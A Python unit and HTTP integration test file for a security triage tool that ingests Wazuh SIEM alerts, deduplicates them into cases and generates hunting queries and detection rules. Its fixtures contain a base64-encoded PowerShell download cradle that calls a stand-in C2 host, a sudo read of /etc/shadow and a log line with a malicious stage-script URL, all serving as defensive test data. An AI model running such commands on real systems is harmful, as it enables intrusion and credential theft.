"""Unit & HTTP integration tests for structured Wazuh SIEM alert ingestion, deduplication, and Respond & Hunt outputs."""

import base64
import io
import json
import os
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
import zipfile
from http.server import ThreadingHTTPServer
from pathlib import Path
from unittest.mock import patch

from triagetool.config import RuntimeConfig
from triagetool.gui.server import _make_handler
from triagetool.response_kit import build_response_kit
from triagetool.storage import HistoryStore
from triagetool.wazuh import compute_alert_fingerprint, ingest_wazuh_alert, parse_wazuh_alert


def _sample_sysmon_alert() -> dict:
    ps_inner = "IEX (New-Object Net.WebClient).DownloadString('http://c2.wazuh-sim.invalid/p.ps1')"
    enc = base64.b64encode(ps_inner.encode("utf-16le")).decode("ascii")
    return {
        "id": "1735412400.42",
        "timestamp": "2026-12-28T22:00:00Z",
        "agent": {"id": "001", "name": "WIN11-LAB", "ip": "192.168.1.50"},
        "rule": {
            "id": "61603",
            "level": 10,
            "description": "Sysmon - Suspicious PowerShell Execution",
            "groups": ["windows", "sysmon", "sysmon_event1"],
            "mitre": {"id": ["T1059.001"], "tactic": ["Execution"], "technique": ["PowerShell"]},
        },
        "data": {
            "win": {
                "system": {"eventID": "1"},
                "eventdata": {
                    "user": "WIN11-LAB\\Analyst",
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "commandLine": f"powershell.exe -nop -w hidden -enc {enc}",
                    "hashes": "SHA256=" + "b" * 64 + ",MD5=" + "c" * 32,
                    "destinationIp": "198.51.100.77",
                    "queryName": "c2.wazuh-sim.invalid",
                },
            }
        },
    }


def _sample_sudo_alert() -> dict:
    return {
        "id": "1735580000.11",
        "timestamp": "2026-12-30T15:01:02Z",
        "agent": {"id": "004", "name": "pop-test-agent", "ip": "10.0.0.22"},
        "rule": {
            "id": "5402",
            "level": 3,
            "description": "Successful sudo to ROOT executed.",
            "groups": ["syslog", "sudo"],
            "mitre": {"id": ["T1548.003"], "tactic": ["Privilege Escalation"]},
        },
        "data": {
            "srcuser": "ham",
            "dstuser": "root",
            "command": "/usr/bin/cat /etc/shadow",
        },
        "full_log": "Dec 30 15:01:02 pop-test-agent sudo: ham : TTY=pts/0 ; PWD=/home/ham ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
    }


def _sample_rule510_alert(ts: str = "2026-12-30T15:05:00Z") -> dict:
    return {
        "id": f"1735580300.{ts[-3:-1]}",
        "timestamp": ts,
        "agent": {"id": "004", "name": "pop-test-agent", "ip": "10.0.0.22"},
        "rule": {
            "id": "510",
            "level": 7,
            "description": "Host-based anomaly detection event (rootcheck).",
            "groups": ["ossec", "rootcheck"],
        },
        "data": {"title": "Trojaned version of file detected (baseline noise check)."},
        "full_log": "Trojaned version of file detected on host pop-test-agent during periodic rootcheck scan.",
    }


class TestWazuhIntegration(unittest.TestCase):
    def test_parse_and_ingest_sysmon_alert_creates_case_and_blast_radius(self):
        alert = _sample_sysmon_alert()
        parsed = parse_wazuh_alert(alert)
        self.assertEqual(parsed["agent_name"], "WIN11-LAB")
        self.assertEqual(parsed["username"], "WIN11-LAB\\Analyst")
        self.assertEqual(parsed["sha256"], "b" * 64)
        self.assertIn("198.51.100.77", parsed["external_ips"])
        self.assertIn("c2.wazuh-sim.invalid", parsed["domains"])
        self.assertEqual(parsed["rule_mitre"]["id"], ["T1059.001"])

        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "wazuh.db"
            st = HistoryStore(db)
            cfg = RuntimeConfig(online=False, cache_path=db)

            out = ingest_wazuh_alert(alert, cfg, st)
            self.assertTrue(out["ok"])
            self.assertFalse(out["deduplicated"])
            self.assertIsNotNone(out["case_id"])
            self.assertEqual(out["result"]["artifact_type"], "command")
            self.assertNotIn(".txt", out["result"]["display_name"])
            self.assertGreaterEqual(out["result"]["risk_score"], 7.0)

            case = st.get_case(out["case_id"])
            assert case is not None
            asset_ids = {(a["asset_type"], a["identifier"]) for a in case["assets"]}
            self.assertIn(("host", "WIN11-LAB"), asset_ids)
            self.assertIn(("user", "WIN11-LAB\\Analyst"), asset_ids)
            self.assertTrue(any(ev["actor"] == "wazuh" for ev in case["timeline"]))
            self.assertEqual(len(case["events"]), 1)
            self.assertEqual(case["events"][0]["occurrences"], 1)
            # Observable artifact types only (no fake .txt script wrapper)
            scan_types = {s["artifact_type"] for s in case["scans"]}
            self.assertIn("command", scan_types)
            self.assertIn("hash", scan_types)
            self.assertIn("ip", scan_types)
            self.assertNotIn("script", scan_types)

            # Second identical alert deduplicates: reuses Case, increments occurrences, adds 0 duplicate artifacts
            scan_count_before = len(case["scans"])
            out2 = ingest_wazuh_alert(alert, cfg, st)
            self.assertEqual(out2["case_id"], out["case_id"])
            self.assertTrue(out2["deduplicated"])
            self.assertEqual(out2["occurrences"], 2)
            self.assertEqual(out2["artifacts_created"], 0)
            case_after = st.get_case(out["case_id"])
            assert case_after is not None
            self.assertEqual(len(case_after["scans"]), scan_count_before)
            self.assertEqual(len(case_after["events"]), 1)
            self.assertEqual(case_after["events"][0]["occurrences"], 2)

            # Distinct host whose name is a prefix ("WIN1") must NOT merge into "WIN11-LAB"
            alert_win1 = json.loads(json.dumps(alert))
            alert_win1["agent"]["name"] = "WIN1"
            alert_win1["data"]["win"]["eventdata"]["hashes"] = "SHA256=" + "D" * 64 + ",IMPHASH=" + "E" * 32
            parsed_w1 = parse_wazuh_alert(alert_win1)
            self.assertEqual(parsed_w1["sha256"], "d" * 64)
            self.assertEqual(parsed_w1["md5"], "")  # Must NOT misread IMPHASH as MD5
            out_win1 = ingest_wazuh_alert(alert_win1, cfg, st)
            self.assertNotEqual(out_win1["case_id"], out["case_id"])

            # Respond & Hunt generates Wazuh DQL and valid local_rules.xml
            kit = build_response_kit(out["result"])
            self.assertIn("data.win.eventdata.hashes", kit["wazuh_dql"])
            self.assertIn("c2.wazuh-sim.invalid", kit["wazuh_dql"])
            xml_str = kit["wazuh_rule_xml"]
            self.assertIn("local_rules.xml", xml_str)
            xml_body = "\n".join(ln for ln in xml_str.splitlines() if not ln.strip().startswith("<!--"))
            root = ET.fromstring(xml_body)
            self.assertEqual(root.tag, "group")
            self.assertGreaterEqual(len(root.findall("rule")), 1)

    def test_sudo_alert_extracts_command_artifact_and_structured_context(self):
        alert = _sample_sudo_alert()
        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "sudo.db"
            st = HistoryStore(db)
            cfg = RuntimeConfig(online=False, cache_path=db)

            out = ingest_wazuh_alert(alert, cfg, st)
            self.assertTrue(out["ok"])
            self.assertIsNotNone(out["case_id"])
            self.assertEqual(out["artifacts_created"], 1)
            self.assertEqual(out["result"]["artifact_type"], "command")
            self.assertEqual(out["result"]["display_name"], "/usr/bin/cat /etc/shadow")
            self.assertNotIn("wazuh_pop-test-agent", out["result"]["display_name"])

            case = st.get_case(out["case_id"])
            assert case is not None
            # Scored artifacts list has ONLY the command artifact (no .txt script wrapper)
            self.assertEqual(len(case["scans"]), 1)
            self.assertEqual(case["scans"][0]["artifact_type"], "command")
            # Structured telemetry event captures host, srcuser, dstuser, command, raw log, and unmodified raw JSON
            self.assertEqual(len(case["events"]), 1)
            ev = case["events"][0]
            self.assertEqual(ev["agent_name"], "pop-test-agent")
            self.assertEqual(ev["agent_id"], "004")
            self.assertEqual(ev["agent_ip"], "10.0.0.22")
            self.assertEqual(ev["srcuser"], "ham")
            self.assertEqual(ev["dstuser"], "root")
            self.assertEqual(ev["command_line"], "/usr/bin/cat /etc/shadow")
            self.assertIn("COMMAND=/usr/bin/cat /etc/shadow", ev["full_log"])
            self.assertEqual(json.loads(ev["raw_json"])["rule"]["id"], "5402")
            # Blast Radius includes host + both srcuser and dstuser
            assets = {(a["asset_type"], a["identifier"]) for a in case["assets"]}
            self.assertIn(("host", "pop-test-agent"), assets)
            self.assertIn(("user", "ham"), assets)
            self.assertIn(("user", "root"), assets)

    def test_rule510_deduplicates_without_fake_script_artifact_and_respects_ignore_list(self):
        a1 = _sample_rule510_alert("2026-12-30T15:05:00Z")
        a2 = _sample_rule510_alert("2026-12-30T15:07:30Z")
        self.assertEqual(
            compute_alert_fingerprint(parse_wazuh_alert(a1)),
            compute_alert_fingerprint(parse_wazuh_alert(a2)),
        )

        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "r510.db"
            st = HistoryStore(db)
            cfg = RuntimeConfig(online=False, cache_path=db)

            out1 = ingest_wazuh_alert(a1, cfg, st)
            self.assertTrue(out1["ok"])
            self.assertFalse(out1["deduplicated"])
            self.assertEqual(out1["occurrences"], 1)
            self.assertEqual(out1["artifacts_created"], 0)
            self.assertIsNone(out1["history_id"])
            self.assertIsNone(out1["result"])
            self.assertIsNotNone(out1["case_id"])

            # Send identical Rule 510 alert a second time -> 1 deduplicated event with occurrences=2, 0 artifacts
            out2 = ingest_wazuh_alert(a2, cfg, st)
            self.assertTrue(out2["ok"])
            self.assertTrue(out2["deduplicated"])
            self.assertEqual(out2["case_id"], out1["case_id"])
            self.assertEqual(out2["occurrences"], 2)
            self.assertEqual(out2["artifacts_created"], 0)

            case = st.get_case(out1["case_id"])
            assert case is not None
            self.assertEqual(len(case["scans"]), 0)
            self.assertEqual(len(case["events"]), 1)
            self.assertEqual(case["events"][0]["occurrences"], 2)
            self.assertEqual(case["events"][0]["first_seen"], "2026-12-30T15:05:00Z")
            self.assertEqual(case["events"][0]["last_seen"], "2026-12-30T15:07:30Z")
            self.assertEqual(case["events"][0]["rootcheck_title"], "Trojaned version of file detected (baseline noise check).")
            wazuh_tl = [t for t in case["timeline"] if t["actor"] == "wazuh"]
            self.assertEqual(len(wazuh_tl), 1)
            self.assertIn("(×2)", wazuh_tl[0]["title"])

            # Optional WAZUH_IGNORED_RULES drops Rule 510 cleanly at ingest
            with patch.dict(os.environ, {"WAZUH_IGNORED_RULES": "510,516"}, clear=False):
                out_ign = ingest_wazuh_alert(a1, cfg, st)
                self.assertTrue(out_ign["ok"])
                self.assertTrue(out_ign["ignored"])
                self.assertIsNone(out_ign["case_id"])
                self.assertEqual(out_ign["artifacts_created"], 0)

    def test_fim_and_network_alerts_extract_typed_observables(self):
        fim_no_hash = {
            "timestamp": "2026-12-30T15:10:00Z",
            "agent": {"id": "005", "name": "linux-web-01", "ip": "10.0.1.10"},
            "rule": {"id": "550", "level": 7, "description": "Integrity checksum changed."},
            "syscheck": {"path": "/etc/sudoers"},
        }
        net_alert = {
            "timestamp": "2026-12-30T15:11:00Z",
            "agent": {"id": "005", "name": "linux-web-01", "ip": "10.0.1.10"},
            "rule": {"id": "5712", "level": 10, "description": "SSHD brute force trying to get access to the system."},
            "data": {"srcip": "203.0.113.88", "dstuser": "root"},
            "full_log": "Dec 30 15:11:00 linux-web-01 sshd[1234]: Failed password for root from 203.0.113.88 callback https://evil-drop.example/stage.sh",
        }
        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "fim_net.db"
            st = HistoryStore(db)
            cfg = RuntimeConfig(online=False, cache_path=db)

            o_fim = ingest_wazuh_alert(fim_no_hash, cfg, st)
            self.assertEqual(o_fim["result"]["artifact_type"], "file")
            self.assertEqual(o_fim["result"]["display_name"], "/etc/sudoers")

            o_net = ingest_wazuh_alert(net_alert, cfg, st)
            self.assertEqual(o_net["case_id"], o_fim["case_id"])
            case = st.get_case(o_fim["case_id"])
            assert case is not None
            types = {s["artifact_type"] for s in case["scans"]}
            self.assertIn("file", types)
            self.assertIn("ip", types)
            self.assertIn("url", types)
            self.assertNotIn("script", types)

    def test_wazuh_http_endpoint_raw_evidence_and_bundle_export(self):
        sudo_alert = _sample_sudo_alert()
        with tempfile.TemporaryDirectory() as td:
            cfg = RuntimeConfig(online=False, cache_path=Path(td) / "srv.db")
            srv = ThreadingHTTPServer(("127.0.0.1", 0), _make_handler(cfg))
            port = srv.server_address[1]
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            try:
                with patch.dict(os.environ, {"TRIAGETOOL_WAZUH_TOKEN": "lab-secret-123"}):
                    # Missing token -> 401
                    bad_req = urllib.request.Request(
                        f"http://127.0.0.1:{port}/api/integrations/wazuh",
                        data=json.dumps(sudo_alert).encode("utf-8"),
                        headers={"Content-Type": "application/json"},
                    )
                    with self.assertRaises(urllib.error.HTTPError) as ctx:
                        urllib.request.urlopen(bad_req)
                    self.assertEqual(ctx.exception.code, 401)

                    # Valid token -> 200 + auto-case + raw evidence + command artifact
                    ok_req = urllib.request.Request(
                        f"http://127.0.0.1:{port}/api/integrations/wazuh",
                        data=json.dumps(sudo_alert).encode("utf-8"),
                        headers={"Content-Type": "application/json", "X-TriageTool-Token": "lab-secret-123"},
                    )
                    resp = json.loads(urllib.request.urlopen(ok_req).read().decode("utf-8"))
                    self.assertTrue(resp["ok"])
                    cid = resp["case_id"]
                    eid = resp["event_id"]
                    self.assertIsNotNone(cid)
                    self.assertIsNotNone(eid)

                    # Raw JSON endpoint returns unmodified original alert payload
                    raw_payload = json.loads(
                        urllib.request.urlopen(f"http://127.0.0.1:{port}/api/cases/{cid}/events/{eid}/raw").read().decode("utf-8")
                    )
                    self.assertEqual(raw_payload["data"]["command"], "/usr/bin/cat /etc/shadow")
                    self.assertEqual(raw_payload["agent"]["name"], "pop-test-agent")

                    # Case Brief HTML renders host, user, command line, and raw log
                    brief = urllib.request.urlopen(f"http://127.0.0.1:{port}/api/cases/{cid}/brief").read().decode("utf-8")
                    self.assertIn("pop-test-agent", brief)
                    self.assertIn("/usr/bin/cat /etc/shadow", brief)
                    self.assertIn("SIEM Telemetry Events", brief)

                    # Evidence Bundle ZIP exports raw_evidence/*.json separately from artifacts/
                    zbytes = urllib.request.urlopen(f"http://127.0.0.1:{port}/api/cases/{cid}/evidence.zip").read()
                    with zipfile.ZipFile(io.BytesIO(zbytes)) as zf:
                        names = zf.namelist()
                        raw_files = [n for n in names if n.startswith("raw_evidence/")]
                        self.assertEqual(len(raw_files), 1)
                        self.assertEqual(json.loads(zf.read(raw_files[0]).decode("utf-8"))["rule"]["id"], "5402")
                        manifest = zf.read("MANIFEST.txt").decode("utf-8")
                        self.assertIn(raw_files[0], manifest)
            finally:
                srv.shutdown()
                srv.server_close()


if __name__ == "__main__":
    unittest.main()
